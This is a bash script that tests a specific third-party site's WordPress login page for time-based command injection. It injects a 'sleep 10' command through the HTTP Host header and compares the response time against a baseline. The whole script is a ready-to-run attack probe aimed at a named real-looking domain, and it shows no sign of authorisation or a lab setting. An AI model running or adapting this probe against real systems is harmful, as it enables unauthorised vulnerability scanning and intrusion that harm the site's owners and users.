#!/bin/bash

TARGET="https://everphone.com/wp-login.php"
# Different payloads to try (Unix and Windows style)
PAYLOAD="example.com; sleep 10;"

echo "--- Starting Time-Based Test ---"
echo "Target: $TARGET"

# 1. Measure Normal Response Time
echo "1. Measuring Normal Baseline..."
TIME_NORMAL=$(curl -s -o /dev/null -w "%{time_total}" $TARGET)
echo "   Normal Time: $TIME_NORMAL seconds"

# 2. Measure Injected Response Time
echo "2. Measuring Injected Payload ($PAYLOAD)..."
# We add the payload to the Host header
TIME_INJECTED=$(curl -s -o /dev/null -H "Host: $PAYLOAD" -w "%{time_total}" $TARGET)
echo "   Injected Time: $TIME_INJECTED seconds"

# 3. Compare the results
# We use python just for floating point math comparison here
DIFF=$(python3 -c "print($TIME_INJECTED - $TIME_NORMAL)")

echo "--- Results ---"
echo "Difference: $DIFF seconds"

# Logic: If difference is greater than 9 seconds, it might be vulnerable
IS_VULN=$(python3 -c "print(1 if $DIFF > 9 else 0)")

if [ "$IS_VULN" -eq 1 ]; then
    echo "POTENTIAL VULNERABILITY DETECTED! (Delay observed)"
else
    echo "No significant delay detected. The payload likely failed."
fi
